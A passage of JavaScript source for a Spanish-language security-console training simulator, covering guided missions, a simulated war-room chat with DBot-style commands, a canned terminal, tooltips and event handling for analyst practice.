    fill: t => { $('#cxWarIn').value = t; $('#cxWarIn').focus(); bang(t); if (t.startsWith('!ip')) emit('fill:ip'); if (t[0] === '@') emit('fill:@'); },
    'war-send': () => war(val('cxWarIn')),
    cancel: () => { closeDialog(); emit('closed'); },
    mission: id => start(id), quit: () => { mission = null; render(); },
    next: () => advance(), guide: (img, l) => startGuide(img, l), again: () => startGuide(mission.img, mission.l),
    typeit: () => typeStep(), gfix: () => { const g = mission.m; S.q.text = g.fix; S.q.pos = undefined; S.q.res = null; S.q.tab = 'Query Results'; render(); emit('fixed'); },
    orig: () => { dialog('La imagen de tu lección', `<div class="cx-shots"><figure><img src="data/study_img/${mission.img}.png" alt="Captura de la lección"><figcaption>${esc(explain(mission.img, mission.l))}</figcaption></figure></div>`, 'cancel', 'Cerrar'); },
    reset: () => { S = fresh(); mission = null; render(); },
    shots: () => { const d = $('#cxDlg'); d.innerHTML = `<h2>Así se ve en la consola real</h2><div class="cx-shots">${shotsOf(S.screen).map(([l, h]) => { const m = lesson(l); return `<figure><img loading="lazy" src="data/study_img/${h}" alt="Captura real de ${INFO[S.screen][0]}"><figcaption>${m ? `<button type="button" class="cx-link" data-lesson-open="${l}">${esc(m.title)}</button>` : ''}</figcaption></figure>`; }).join('')}</div><div class="cx-row cx-end">${btn('cancel', 'Cerrar', 'primary')}</div>`; d.showModal(); },
  };

  function move(k, d) {
    const p = S.policies; [p[k], p[k + d]] = [p[k + d], p[k]]; S.polDirty = true; render();
    if (policyFor(ep('SRV-FILE-02')).name === 'Servidores críticos') emit('policy-ok');
  }
  const wpush = (who, text, kind = 'history', cmd = '') => S.war.push({ who, text, kind, cmd, t: now(), tags: [] });
  function war(text) {
    if (!text) return;
    const c = theCase(), cmd = /^[!/]/.test(text);
    wpush('Tú', text, cmd ? 'cmd' : 'chat');
    const ip = /^!ip\s+(?:ip=)?"?([\d.]+)/i.exec(text), pr = /^!print\s+value="?([^"]*)"?/i.exec(text), set = /^!set\s+key="?([^"\s]+)"?/i.exec(text);
    if (ip) wpush('DBot', `IP: ${ip[1]}\nVeredicto: ${REPUTATION[ip[1]] || 'Unknown'}\nGuardado en los datos de contexto (JSON).`, 'cmd', text);
    else if (pr) wpush('DBot', pr[1], 'cmd', text);
    else if (set) wpush('DBot', `Key ${set[1]} set`, 'cmd', text);
    else if (/^\/assign/.test(text)) { c.assignee = 'Tú'; wpush('Sistema', 'Caso asignado a ti.'); }
    else if (cmd) wpush('DBot', 'Ese comando no está en el simulador. Prueba !ip, !Print o !Set.', 'cmd', text);
    render();
    $('#cxWarIn').focus();
    emit(ip ? 'war:ip' : 'war');
  }
  // Debug issue (Alt + clic derecho): el issue completo en JSON o en árbol
  const debugObj = i => ({ alert_id: i.alert_id, name: i.alert_name, severity: i.severity, source: i.alert_source, category: catOf(i), host_name: i.host_name, host_ip: i.host_name && ep(i.host_name) ? ep(i.host_name).ip_address : null, user_name: i.user_name,
    mitre_tactic: TACTIC[i.alert_id] || null, mitre_technique: i.mitre_technique, action: i.action, case_id: i.incident_id, status: i.status, assignee: i.assignee, starred: !!i.starred, excluded: !!i.excluded, cgo_name: cgoName(i) || null, stitched: !!(chainOf(i) || i.cloud),
    observation_time: new Date(i._time).toISOString(), tags: [`DS:${DATA_SRC[i.alert_source] || i.alert_source}`], ...(i.cloud ? { cloud_account: i.cloud.account, caller_ip: i.cloud.ip } : {}) });
  function debugDialog() {
    const i = issue(S.dbg), v = S.dbgv || 'Json View', o = debugObj(i), json = JSON.stringify(o, null, 2);
    dialog(`Issue Id: ${i.alert_id}`, `<div class="cx-row"><div class="cx-seg">${['Json View', 'Tree View'].map(t => `<button type="button" data-cx="dbgv|${t}" class="${t === v ? 'on' : ''}" aria-pressed="${t === v}">${t}</button>`).join('')}</div><input id="cxDbgS" class="cx-in" type="search" placeholder="🔍 Search" aria-label="Buscar en el issue">${link('dbgcopy', 'Copy to clipboard')}</div>
      ${v === 'Json View' ? `<pre class="cx-json cx-num">${json.split('\n').map((l, n) => `<span data-n="${n + 1}">${esc(l)}</span>`).join('\n')}</pre>` : `<ul class="cx-tree">${Object.entries(o).map(([k, x]) => `<li data-n><b>${k}</b>: ${esc(Array.isArray(x) ? x.join(', ') : x)}</li>`).join('')}</ul>`}
      <p class="cx-muted">Aquí están todos los campos del issue, también los que la tabla no muestra. Sirve para revisar por qué una regla lo generó o lo agrupó.</p>`, 'cancel', 'Close');
  }
  // Autocompletado de "!\": a la izquierda los scripts que calzan, a la derecha la descripción y sus argumentos
  function bang(v, hover) {
    const pop = $('#cxBang'), m = /^!(\S*)(\s[^]*)?$/.exec(v);
    if (!pop) return;
    const exact = m && SCRIPTS.find(x => x[0].split(' ')[0].toLowerCase() === m[1].toLowerCase());
    const list = m && m[2] === undefined ? SCRIPTS.filter(x => x[0].toLowerCase().includes(m[1].toLowerCase())) : [];
    const cur = SCRIPTS.find(x => x[0] === hover) || exact || list[0];
    if (!m || (m[2] !== undefined && !exact)) { pop.hidden = true; return; }
    pop.innerHTML = `${list.length || m[2] === undefined ? `<div class="cx-bl"><small class="cx-muted">Click Shift+Left arrow to collapse</small><b>Scripts (+100)</b>${list.map(x => `<button type="button" data-cx="bang|${esc(x[0])}" class="${x === cur ? 'on' : ''}">${esc(x[0])}</button>`).join('') || '<p class="cx-muted">No scripts found</p>'}</div>` : ''}
      ${cur ? `<div class="cx-br"><b>${esc(cur[0])}</b><p>${esc(cur[1])}</p><h5>Arguments</h5><table>${cur[2].map(([n, d]) => `<tr><td>${n.endsWith('*') ? `${esc(n.slice(0, -1))}<span class="cx-req">*</span>` : esc(n)}</td><td>${esc(d)}</td></tr>`).join('')}</table></div>` : ''}`;
    pop.hidden = false;
  }
  function term(cmd) {
    const c = cmd.toLowerCase(), e = ep(S.host), out = {
      whoami: 'nt authority\\system', ipconfig: `IPv4 Address: ${e.ip_address}`,
      tasklist: ((CHAINS[S.host] || { nodes: [] }).nodes.filter(n => !S.killed[`${S.host}|${n.id}`]).map(n => n.name).join('\n')) || 'svchost.exe',
      netstat: S.host === 'WS-FIN-07' && !S.killed['WS-FIN-07|dll'] && !e.isolated ? 'TCP  10.10.20.57:50211  185.220.101.47:443  ESTABLISHED' : 'Sin conexiones externas activas',
    }[c] || `'${cmd}' no está en el simulador. Prueba: whoami, ipconfig, tasklist, netstat`;
    S.term.push([cmd, out]); render(); $('#cxTermIn').focus(); emit(`cmd:${c}`);
  }

  // ---------------------------------------------------------------- misiones
  const done = () => api.store().console;
  function start(id) { const m = MISSIONS.find(x => x.id === id); if (!m) return; closeDialog(); $('#resumeBar').hidden = true; S = fresh(); mission = { m, i: 0 }; render(); $('#cx').scrollIntoView({ block: 'start' }); }
  const step = () => mission && mission.m.steps[mission.i];
  function emit(ev) {
    const st = step();
    if (st && st[1] && st[1].toLowerCase() === ev.toLowerCase()) advance();
  }
  function advance() {
    if (++mission.i === mission.m.steps.length && !mission.img) { done()[mission.m.id] = Date.now(); api.save(); }
    render.mission(); target();
  }
  // "set:ruta=valor" y "type:texto": pasos de escribir, que también se pueden completar con un botón
  const TYPED = /^(?:set:([^=]+)=|(type):|(hq):)([^]*)$/;
  function typeStep() {
    const [, path, , hq, v] = TYPED.exec(step()[1]);
    const el = path ? [...document.querySelectorAll('#cx [data-cx-f], #cxDlg [data-cx-f]')].find(e => e.dataset.cxF === path) : $(hq ? '#cxHq' : '#cxXql');
    if (!el) return api.toast('Primero vuelve a la pantalla del paso anterior');
    if (el.type === 'checkbox') return el.click();
    el.value = v;
    el.dispatchEvent(new Event(el.tagName === 'SELECT' ? 'change' : 'input', { bubbles: true }));
  }

  // ---------- guía de cada imagen de Estudio ----------
  const GUIDES = window.CONSOLE_GUIDES, byImg = new Map(Object.entries(GUIDES).flatMap(([id, g]) => g.imgs.split(' ').map(p => [p.split(':')[0], id])));
  const FROM = new Map(Object.values(GUIDES).flatMap(g => g.imgs.split(' ').map(p => p.split(':')).filter(p => p[1]).map(([p, n]) => [p, +n])));
  const byXql = new Map(window.CONSOLE_XQL.flatMap(g => g.imgs.map(i => [i, g]))), SHOT = new Map(window.CONSOLE_SHOTS.map(x => [x[1].slice(0, 14), x[2].split('|')]));
  // Primero los pasos escritos a mano; después la consulta de la imagen, la captura con recuadros y, si no hay más, la pantalla parecida
  function guideFor(img) {
    const own = GUIDES[byImg.get(img.slice(0, 6))], q = byXql.get(img), shot = SHOT.get(img);
    if (own) return own.mission ? MISSIONS.find(m => m.id === own.mission) : own;
    if (q) return { t: 'Practica la consulta de la imagen', xql: q.xql, fix: q.fix, steps: q.fix
      ? [['La consulta ya está escrita, tal como sale en la lección. Aprieta Run: a propósito no va a funcionar como esperas.', 'run', [cx('xrun')]], [`${q.look} Aprieta "Escribir la corrección".`, 'fixed', ['.cx-code-box']], ['Ya quedó corregida en el editor. Aprieta Run otra vez y mira la diferencia.', 'run-ok', [cx('xrun')]]]
      : [['La consulta de la lección ya está escrita, adaptada a los datos del simulador. Aprieta Run.', 'run', [cx('xrun')]], [q.look, null, ['.cx-main > .cx-seg', '.cx-main > .cx-scroll']]], fin: 'Ahora cambia algo en el editor (un valor, un campo o el límite) y aprieta Run otra vez: así se aprende qué hace cada parte.' };
    if (window.CONSOLE_HOTSPOTS[img]) { const n = window.CONSOLE_HOTSPOTS[img].length; return { t: 'Captura guiada', shot: true, steps: [[n > 1 ? `Es la captura real de tu lección. Aprieta los ${n} recuadros de la imagen.` : 'Es la captura real de tu lección. Aprieta el recuadro de la imagen.', 'hot', ['.cx-hot:not(.hit)']]] }; }
    if (shot) return { t: `La pantalla ${INFO[shot[0]][0]}`, open: shot, steps: [['El simulador no tiene este detalle exacto, pero esta es su pantalla. Compárala con la captura y explora.', null, ['.cx-head']]], fin: 'Pasa el mouse sobre cualquier cosa para saber qué es.' };
    return null;
  }
  // Texto "Qué muestra la imagen" de la lección
  function explain(img, l) {
    for (const m of [lesson(l), ...(window.XSIAM_STUDY || [])]) for (const b of m ? m.blocks : []) {
      if (!b.html.includes(img)) continue;
      const im = new DOMParser().parseFromString(b.html, 'text/html').querySelector(`img[src*="${img}"]`), p = im && im.closest('figure') && im.closest('figure').querySelector('.img-explica');
      if (p) return p.textContent.replace(/^\s*Qué muestra la imagen:\s*/, '');
    }
    return '';
  }
  const imgsOf = l => [...new Set([...(lesson(l) ? lesson(l).blocks.map(b => b.html).join('') : '').matchAll(/study_img\/([0-9a-f]{14})/g)].map(x => x[1]))].filter(guideFor);
  function startGuide(img, l) {
    const m = guideFor(img);
    if (!m) return render();
    closeDialog();
    $('#resumeBar').hidden = true;
    S = fresh(); mission = { m, i: 0, img, l };
    if (m.xql) { S.screen = 'xql'; S.q.text = m.xql; S.q.name = 'Consulta de la lección'; }
    if (m.shot) { S.screen = 'shot'; S.shot = { id: img, hit: [] }; }
    if (m.open) { S.screen = INFO[m.open[0]] ? m.open[0] : 'dashboard'; if (S.screen === 'cases' && m.open[1]) { S.tab = m.open[1]; S.cview = 'split'; } }
    document.title = `Simulador · ${m.t}`;
    try { history.replaceState(null, '', `?${new URLSearchParams({ guia: img, l: l || '' })}#console`); } catch (e) { /* file:// sin history */ }
    render();
    // Misión que sigue a una imagen de la mitad: los pasos anteriores se hacen solos, para abrir en la pantalla de la imagen
    for (let n = 0, to = FROM.get(img.slice(0, 6)) || 0; mission.i < to && n < 80; n++) {
      target();
      const ev = step()[1];
      if (!ev) advance(); else if (TYPED.test(ev)) typeStep(); else if (aim) aim.click(); else break;
    }
    scrollTo(0, 0);
  }

  // ---------- burbuja que acompaña cada paso ----------
  const coach = document.createElement('div');
  coach.id = 'cxCoach'; coach.className = 'cx-coach'; coach.popover = 'manual';
  let aim = null;
  function target() {
    document.querySelectorAll('.cx-target').forEach(e => e.classList.remove('cx-target'));
    const st = step(), d = $('#cxDlg'), old = aim;
    aim = st ? st[2].map(s => document.querySelector(`${d.open ? '' : `#cx ${s}, `}#cxDlg ${s}`)).filter(e => e && e.checkVisibility()).pop() || null : null;
    if (aim && /checkbox|radio/.test(aim.type)) aim = aim.closest('label'); // que se vea el nombre de lo que se marca
    if (aim) aim.classList.add('cx-target');
    if (!st || (d.open && !aim && st[1])) { if (coach.matches(':popover-open')) coach.hidePopover(); return; }
    const tools = `${st[1] ? '' : btn('next', mission.i + 1 < mission.m.steps.length ? 'Siguiente' : 'Terminar', 'primary')}${st[1] && TYPED.test(st[1]) ? btn('typeit', 'Hazlo por mí') : ''}${st[1] === 'fixed' ? btn('gfix', 'Escribir la corrección', 'primary') : ''}`;
    coach.innerHTML = `${mission.m.steps.length > 1 ? `<small>Paso ${mission.i + 1} de ${mission.m.steps.length}</small>` : ''}<p>${esc(st[0])}</p>${aim || !st[1] ? '' : '<p><i>No veo en pantalla lo que toca apretar. Vuelve al paso anterior o reinicia la guía.</i></p>'}${tools ? `<div>${tools}</div>` : ''}`;
    // Con un cuadro modal abierto, lo de afuera no recibe clics: la burbuja se muda adentro
    const home = d.open ? d : $('#view-console');
    if (coach.parentElement !== home) home.append(coach);
    if (!coach.matches(':popover-open')) coach.showPopover();
    if (aim && aim !== old) { const r = aim.getBoundingClientRect(), top = $('#cxMission').getBoundingClientRect().bottom; if (r.top < (d.open ? 0 : top) || r.bottom > innerHeight || r.right > innerWidth || r.left < 0) aim.scrollIntoView({ block: r.height > innerHeight / 2 ? 'start' : 'center', inline: 'nearest' }); }
    place();
  }
  // Prueba los cuatro lados y se queda con el que menos tapa
  function place() {
    if (!coach.matches(':popover-open')) return;
    const w = coach.offsetWidth, h = coach.offsetHeight, W = innerWidth, H = innerHeight, put = (x, y) => { coach.style.left = `${x}px`; coach.style.top = `${y}px`; };
    if (!aim || !aim.isConnected) return put(W - w - 20, H - h - 20);
    const r = aim.getBoundingClientRect(), fit = (v, max) => Math.max(8, Math.min(v, max - 8));
    const avoid = [r, ...[$('#cxMission'), ...document.querySelectorAll('#cxMenu:not([hidden]), #cxMenu .cx-sub > div:not([hidden]), #cxDlg[open] .cx-end, #cxNav button, .cx-shotimg, #cxMain :is(button, input, select), #cxDlg[open] :is(button:not(#cxCoach *), input, select)')].map(e => e.getBoundingClientRect())];
    // Tapar lo que hay que apretar es lo peor; alejarse también cuesta
    const cost = ([x, y]) => 60 * Math.hypot(Math.max(0, x - r.right, r.left - x - w), Math.max(0, y - r.bottom, r.top - y - h)) + avoid.reduce((s, b) => s + (b === r ? 1000 : 1) * Math.max(0, Math.min(x + w, b.right) - Math.max(x, b.left)) * Math.max(0, Math.min(y + h, b.bottom) - Math.max(y, b.top)), 0);
    const spots = [[r.right + 14, r.top - 6], [r.left, r.bottom + 14], [r.left, r.top - h - 14], [r.left - w - 14, r.top - 6], [W - w - 20, H - h - 20], [r.left, H - h - 20]].map(([x, y]) => [fit(x, W - w), fit(y, H - h)]);
    put(...spots.reduce((a, b) => (cost(b) < cost(a) ? b : a)));
  }

  // ---------------------------------------------------------------- dibujo
  const lesson = id => (window.XSIAM_STUDY || []).find(m => m.id === id);
  const shotsOf = scr => (window.CONSOLE_SHOTS || []).filter(x => x[2].split('|')[0] === scr).slice(0, 8);
  function render() {
    // El control que se estaba usando se redibuja: se le devuelve el foco
    const used = document.activeElement && document.activeElement.dataset.cxF;
    closeMenu();
    hideTip();
    const [title, text, lessons] = INFO[S.screen];
    $('#cxNav').innerHTML = NAV.map(([g, items]) => `<div><h3>${g}</h3>${items.map(s => s[0] === '#' ? `<h4>${s.slice(1)}</h4>` : `<button type="button" data-cx="go|${s}" class="${s === (PARENT[S.screen] || S.screen) ? 'on' : ''}" ${s === (PARENT[S.screen] || S.screen) ? 'aria-current="page"' : ''}>${INFO[s][0]}</button>`).join('')}</div>`).join('');
    $('#cxMain').innerHTML = SCREENS[S.screen]();
    $('#cxInfo').innerHTML = `<p><b>${title}.</b> ${text}</p><div class="row">${lessons.map(l => `<button type="button" class="btn btn-sm" data-lesson-open="${l}">📘 ${esc(lesson(l) ? lesson(l).title : l)}</button>`).join('')}${shotsOf(S.screen).length ? '<button type="button" class="btn btn-sm" data-cx="shots">🖼 Ver capturas reales</button>' : ''}</div>`;
    if (used) { const e = [...document.querySelectorAll('#cxMain [data-cx-f]')].find(x => x.dataset.cxF === used); if (e) e.focus({ preventScroll: true }); }
    render.mission();
    target();
  }
  render.mission = () => {
    if (mission && mission.img) return guideBar();
    const d = done(), m = mission && mission.m, fin = m && mission.i >= m.steps.length, next = fin && MISSIONS.find(x => !d[x.id]);
    $('#cxMission').classList.remove('guide');
    $('#cxMission').classList.toggle('on', !!m); // fija arriba mientras dura la misión
    $('#cxMission').innerHTML = !m
      ? `<h2>Misiones <span class="faint">${MISSIONS.filter(x => d[x.id]).length} de ${MISSIONS.length}</span></h2><p class="faint">Elige una y sigue el botón resaltado, o explora la consola libremente.</p><div class="cx-missions">${MISSIONS.map(x => `<button type="button" class="btn" data-cx="mission|${x.id}">${d[x.id] ? '✅' : '○'} ${x.t}</button>`).join('')}</div>`
      : `<div class="cx-mhead"><h2>${m.t}</h2><button type="button" class="btn btn-sm" data-cx="quit">Salir</button></div>${fin ? '' : `<p class="sr-only" aria-live="polite"><span class="faint">Paso ${mission.i + 1} de ${m.steps.length}.</span> <b>${m.steps[mission.i][0]}</b></p>`}${fin ? `<div class="callout-study exam"><b>Misión completa.</b> ${m.fin}</div><div class="row"><button type="button" class="btn btn-sm" data-lesson-open="${m.l}">📘 Repasar la lección</button>${next ? `<button type="button" class="btn btn-sm btn-primary" data-cx="mission|${next.id}">Siguiente: ${next.t}</button>` : ''}</div>` : ''}`;
  };

  // Barra de la guía: la pestaña se abrió desde una imagen de Estudio
  function guideBar() {
    const { m, i, img, l } = mission, fin = i >= m.steps.length, all = imgsOf(l), at = all.indexOf(img), next = all[at + 1];
    $('#cxMission').classList.add('on', 'guide');
    $('#cxMission').innerHTML = `<div class="cx-mhead"><h2>${esc(m.t)} <span class="faint">${at >= 0 ? `· imagen ${at + 1} de ${all.length} de esta lección` : ''}</span></h2><div class="row"><button type="button" class="btn btn-sm" data-cx="orig">🖼 Ver la imagen de la lección</button><button type="button" class="btn btn-sm" data-cx="again">↺ Repetir</button><button type="button" class="btn btn-sm" data-cx="quit">Explorar libre</button></div></div>
      ${fin ? `<div class="callout-study exam" aria-live="polite"><b>✅ Listo.</b> ${esc(m.shot ? explain(img, l) : m.fin)}</div><div class="row">${next ? `<button type="button" class="btn btn-sm btn-primary" data-cx="guide|${next}|${esc(l)}">Siguiente imagen de la lección</button>` : ''}<span class="faint">Para volver a leer, cierra esta pestaña: tu lección sigue abierta donde la dejaste.</span></div>` : `<p class="sr-only" aria-live="polite">Paso ${i + 1} de ${m.steps.length}. ${esc(m.steps[i][0])}</p>`}`;
  }

  // ---------------------------------------------------------------- leyendas al pasar el mouse
  const TIPS = window.CONSOLE_TIPS;
  const tipKey = s => s.toLowerCase().replace(/\s+/g, ' ').replace(/\s*\(\d+\)$/, '').replace(/^[+↺·\s]+|[›:·\s]+$/g, '').trim();
  const look = k => Object.hasOwn(TIPS, k) ? TIPS[k] : '';
  function tipOf(el) {
    if (el.dataset.tip) return el.dataset.tip;
    const own = [...el.childNodes].filter(n => n.nodeType === 3).map(n => n.nodeValue).join(' ');
    const all = el.textContent.length < 80 ? tipKey(el.textContent) : '';
    // "#malware": encabezado de columna, cuando significa otra cosa que el mismo texto en una celda; "5Casos abiertos" → sin el número
    return (el.tagName === 'TH' && look('#' + all)) || look(tipKey(own)) || look(all) || look(all.replace(/^[\d/]+/, '')) || (el.dataset.cx && look('@' + el.dataset.cx.split('|')[0])) || '';
  }
  // Sube desde lo que está bajo el mouse hasta encontrar algo con leyenda
  function findTip(el) {
    for (; el && el.id !== 'cx' && el.id !== 'cxDlg'; el = el.parentElement) { const text = tipOf(el); if (text) return { el, text }; }
    return null;
  }
  let tipTimer = null, tipEl = null;
  function hideTip() {
    clearTimeout(tipTimer);
    if (tipEl) { tipEl.removeAttribute('aria-describedby'); tipEl.classList.remove('cx-tipped'); tipEl = null; }
    const t = $('#cxTip');
    if (t.popover && t.matches(':popover-open')) t.hidePopover();
  }
  function showTip(hit) {
    hideTip();
    if (!hit.el.isConnected) return;
    const t = $('#cxTip'), r = hit.el.getBoundingClientRect();
    tipEl = hit.el;
    t.textContent = hit.text;
    t.showPopover(); // capa superior: también se ve encima de los cuadros de diálogo
    tipEl.setAttribute('aria-describedby', 'cxTip');
    tipEl.classList.add('cx-tipped');
    // En menús va al costado, para no tapar la opción siguiente
    const nav = hit.el.closest('.cx-nav'), menu = hit.el.closest('.cx-menu');
    if ((nav && innerWidth > 860) || (menu && r.left > t.offsetWidth + 16)) {
      t.style.top = `${Math.max(8, Math.min(r.top, innerHeight - t.offsetHeight - 8))}px`;
      t.style.left = `${nav ? nav.getBoundingClientRect().right + 8 : r.left - t.offsetWidth - 8}px`;
      return;
    }
    const below = r.bottom + 8, top = below + t.offsetHeight > innerHeight - 8 ? r.top - t.offsetHeight - 8 : below;
    t.style.top = `${Math.max(8, top)}px`;
    t.style.left = `${Math.max(8, Math.min(r.left, innerWidth - t.offsetWidth - 8))}px`;
  }
  function initTips(root) {
    root.addEventListener('mouseover', e => {
      const hit = e.target.closest('#cx, #cxDlg') && findTip(e.target);
      if (hit && hit.el === tipEl) return;
      hideTip();
      if (hit) tipTimer = setTimeout(showTip, 300, hit);
    });
    root.addEventListener('mouseleave', hideTip);
    root.addEventListener('focusin', e => { const hit = e.target.matches(':focus-visible') && e.target.closest('#cx, #cxDlg') && findTip(e.target); if (hit) showTip(hit); });
    root.addEventListener('focusout', hideTip);
    root.addEventListener('click', hideTip);
    root.addEventListener('keydown', e => { if (e.key === 'Escape') hideTip(); });
    window.addEventListener('scroll', hideTip, { passive: true, capture: true });
  }

  let ready = false;
  function init(a) {
    api = a;
    if (ready) return render();
    ready = true;
    S = fresh();
    const root = $('#view-console');
    if ('popover' in root) initTips(root);
    root.addEventListener('click', e => {
      if (e.target.closest('[data-lesson-open], [data-go]')) return closeDialog();
      const b = e.target.closest('[data-cx]');
      if (!b) { if (!e.target.closest('#cxMenu')) closeMenu(); return; }
      const [name, ...args] = b.dataset.cx.split('|');
      if (name === 'case' || name === 'card') closeDialog();
      if (!['menu', 'sub', 'saveas'].includes(name)) closeMenu();
      ACT[name](...args, b);
    });
    root.addEventListener('contextmenu', e => {
      const r = e.target.closest('[data-row]');
      const td = e.target.closest('td');
      if (r) { e.preventDefault(); S.alt = e.altKey; S.icell = td ? td.dataset.k : null; openMenu(...r.dataset.row.split('|'), e.clientX, e.clientY, td ? td.cellIndex : 0); }
    });
    root.addEventListener('input', e => {
      if (e.target.id === 'cxXql') { S.q.text = e.target.value; $('#cxGut').textContent = gutter(S.q.text); e.target.rows = Math.max(5, S.q.text.split('\n').length + 1); }
      if (e.target.id === 'cxSpl') S.q.spl = e.target.value;
      if (e.target.id === 'cxWarIn') { bang(e.target.value); if (/^!/.test(e.target.value)) emit('bang'); if (/^!ip\s+(?:ip=)?185\.220\.101\.47\s*$/i.test(e.target.value)) emit('fill:ip'); }
      if (e.target.id === 'cxQA') { const t = e.target.value.toLowerCase(); document.querySelectorAll('#cxDlg .cx-qa button').forEach(b => { b.hidden = !b.textContent.toLowerCase().includes(t); }); }
      if (e.target.id === 'cxDbgS') { const t = e.target.value.toLowerCase(); document.querySelectorAll('#cxDlg [data-n]').forEach(l => l.classList.toggle('hit', !!t && l.textContent.toLowerCase().includes(t))); if (t) emit('dbgsearch'); }
      if (e.target.id === 'cxUs') { const t = e.target.value.toLowerCase(); document.querySelectorAll('#cxMenu [data-cx^="cassign|"]').forEach(b => { b.hidden = !b.textContent.toLowerCase().includes(t); }); }
      if ('fs' in e.target.dataset) { const t = e.target.value.trim().toLowerCase(); e.target.parentElement.querySelectorAll('[data-flt]').forEach(r => { r.hidden = !r.dataset.flt.includes(t); }); }
      if (e.target.id === 'cxWvS') { const t = e.target.value, txt = S.war[S.wview].text; $('#cxWvP').innerHTML = t ? txt.split(t).map(esc).join(`<mark>${esc(t)}</mark>`) : esc(txt); if (t) emit('wsearch'); }
      if (e.target.id === 'cxXql') emit(`type:${e.target.value.trim().replace(/\s+/g, ' ')}`);
      if (e.target.id === 'cxHq') { const t = e.target.value.trim().toLowerCase(); document.querySelectorAll('.cx-help .cx-qcard').forEach(c => { c.hidden = !c.textContent.toLowerCase().includes(t); }); emit(`hq:${t}`); }
      if (e.target.dataset.cxF && e.target.tagName !== 'SELECT' && !/checkbox|radio/.test(e.target.type)) setField(e.target, e.target.value);
    });
    root.addEventListener('focusout', e => { if (e.target.id === 'cxXql') S.q.pos = e.target.selectionStart; });
    root.addEventListener('mouseover', e => { const b = e.target.closest('#cxBang [data-cx^="bang|"]'); if (b && !b.classList.contains('on')) bang($('#cxWarIn').value, b.dataset.cx.slice(5)); });
    root.addEventListener('toggle', e => { if (e.target.tagName === 'DETAILS') target(); }, true);
    $('#cxDlg').addEventListener('close', () => target());
    window.addEventListener('scroll', place, { passive: true, capture: true });
    window.addEventListener('resize', place);
    root.addEventListener('change', e => {
      const k = e.target.dataset.cxChange;
      if (e.target.dataset.cxF && (e.target.tagName === 'SELECT' || /checkbox|radio/.test(e.target.type))) setField(e.target, e.target.type === 'checkbox' ? e.target.checked : e.target.value);
      if (e.target.name === 'cxPT') emit(`ptype:${e.target.value}`);
      if (e.target.name === 'cxCol' && e.target.checked) emit(`col:${e.target.value}`);
      if (e.target.id === 'cxRes') document.querySelectorAll('#cxDlg [data-cx^="do-resolve"]').forEach(b => { b.disabled = !e.target.value; });
      if (e.target.id === 'cxCName') { theCase().title = e.target.value.trim(); render(); emit('cname'); }
      if (k === 'csort' || k === 'cmine' || k === 'wtag') { S[k] = e.target.value; render(); }
      if (k === 'mins') { S.mins = e.target.checked; render(); }
      if (k === 'region') { S.region = e.target.checked; render(); emit('region'); }
      if (k === 'eview') { S.eview = e.target.value; render(); emit(`eview:${e.target.value}`); }
      if (k === 'iview') { S.filter = e.target.value; render(); }
      if (e.target.classList.contains('cxIs')) { const id = Number(e.target.value); S.isel = e.target.checked ? [...S.isel, id] : S.isel.filter(x => x !== id); render(); }
      if (k && k.startsWith('wf|')) { S.wf[k.slice(3)] = !e.target.checked; render(); }
      if (k === 'hall') e.target.closest('.cx-asub').querySelectorAll('.cxH').forEach(x => { x.checked = e.target.checked; });
      if (e.target.name === 'cxT') emit(`trigger:${e.target.value}`);
      if (k === 'time') { S.q.time = e.target.value; render(); emit('time'); }
      if (k === 'gcol') { S.q.gcol = e.target.value; render(); }
      if (k === 'poltest') { S.polTest = e.target.value; render(); }
    });
    root.addEventListener('submit', e => {
      const k = e.target.dataset.cxForm;
      if (!k) return;
      e.preventDefault();
      if (k === 'war') war(val('cxWarIn'));
      if (k === 'term' && val('cxTermIn')) term(val('cxTermIn'));
    });
    root.addEventListener('keydown', e => {
      if (e.target.id === 'cxXql' && e.key === 'Enter' && (e.ctrlKey || e.metaKey)) { e.preventDefault(); return ACT.xrun(); }
      if (e.ctrlKey && e.key === ';' && $('#cxWarIn')) { e.preventDefault(); return $('#cxWarIn').focus(); }
      if (e.target.id === 'cxWarIn' && e.key === 'Escape') $('#cxBang').hidden = true;
      const m = $('#cxMenu');
      if (m.hidden) return;
      if (e.key === 'Escape') closeMenu();
      if (e.key === 'ArrowDown' || e.key === 'ArrowUp') {
        e.preventDefault();
        const l = [...m.querySelectorAll('button:not([disabled])')].filter(b => b.offsetParent);
        l[(l.indexOf(document.activeElement) + (e.key === 'ArrowDown' ? 1 : l.length - 1)) % l.length].focus();
      }
    });
    // "Open in new tab" y "Copy query url": la pantalla viene en la dirección
    const p = new URLSearchParams(location.search), i = issue(p.get('issue'));
    if (/^[0-9a-f]{14}$/.test(p.get('guia'))) return startGuide(p.get('guia'), p.get('l'));
    if (p.get('cx') === 'case' && caseById(p.get('case'))) { S.caseId = Number(p.get('case')); S.screen = 'cases'; S.cview = 'split'; }
    if (p.get('cx') === 'xql') return openQuery({ name: p.get('name') || 'XQL-QUERY', xql: p.get('q') || '' });
    if (p.get('cx') === 'issues' && i) { S.screen = 'issues'; S.ipanel = i.alert_id; }
    if (/^(causality|timeline)$/.test(p.get('cx')) && i && (chainOf(i) || (i.cloud && p.get('cx') === 'causality'))) { S.issue = i.alert_id; S.node = p.get('node'); S.screen = p.get('cx'); }
    render();
  }

  // data-cx-f="f.vals.HOST NAME" guarda el valor en S.f.vals['HOST NAME']
  function setField(el, value) {
    const keys = el.dataset.cxF.split('.'), last = keys.pop();
    keys.reduce((o, k) => o[k], S)[last] = value;
    if ('cxR' in el.dataset) render();
    emit(`set:${el.dataset.cxF}=${value}`);
  }
  window.CONSOLE = { init, missions: MISSIONS, info: INFO, findTip, guideFor };
})();
